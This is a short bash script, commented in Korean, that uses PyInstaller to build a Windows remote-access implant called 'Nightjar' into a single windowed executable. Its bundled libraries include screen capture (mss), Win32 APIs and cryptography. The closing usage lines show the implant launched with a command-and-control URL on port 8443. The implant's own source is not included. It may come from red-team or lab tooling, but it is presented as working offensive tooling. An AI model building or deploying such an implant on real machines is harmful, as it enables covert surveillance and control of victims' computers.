#!/usr/bin/env bash
# Nightjar 임플란트 PyInstaller 빌드 (Windows)
#
# 사용: ./build_implant.sh
# 결과: dist/nightjar.exe

set -euo pipefail
cd "$(dirname "$0")/.."

DIST_DIR="build/dist"

echo "[*] Nightjar 임플란트 빌드"

if [ ! -d ".venv" ]; then
    echo "[i] .venv 없음, uv 로 생성"
    uv venv .venv
    uv pip install --python .venv/bin/python pyinstaller pywin32 mss pillow cryptography
fi

.venv/bin/python -m PyInstaller \
    --onefile \
    --windowed \
    --name nightjar \
    --distpath "$DIST_DIR" \
    --workpath "build/work-implant" \
    --specpath "build" \
    --hidden-import win32api \
    --hidden-import win32con \
    --hidden-import win32gui \
    --hidden-import pythoncom \
    --hidden-import mss \
    --hidden-import PIL \
    --hidden-import cryptography \
    implant/main.py

echo "[+] 빌드 완료: $DIST_DIR/nightjar.exe"
echo "    크기: $(du -h "$DIST_DIR/nightjar.exe" | cut -f1)"
echo ""
echo "[i] 사용:"
echo "    $DIST_DIR/nightjar.exe --c2-url http://192.168.1.10:8443"
echo "    $DIST_DIR/nightjar.exe --c2-url https://192.168.1.10:8443"
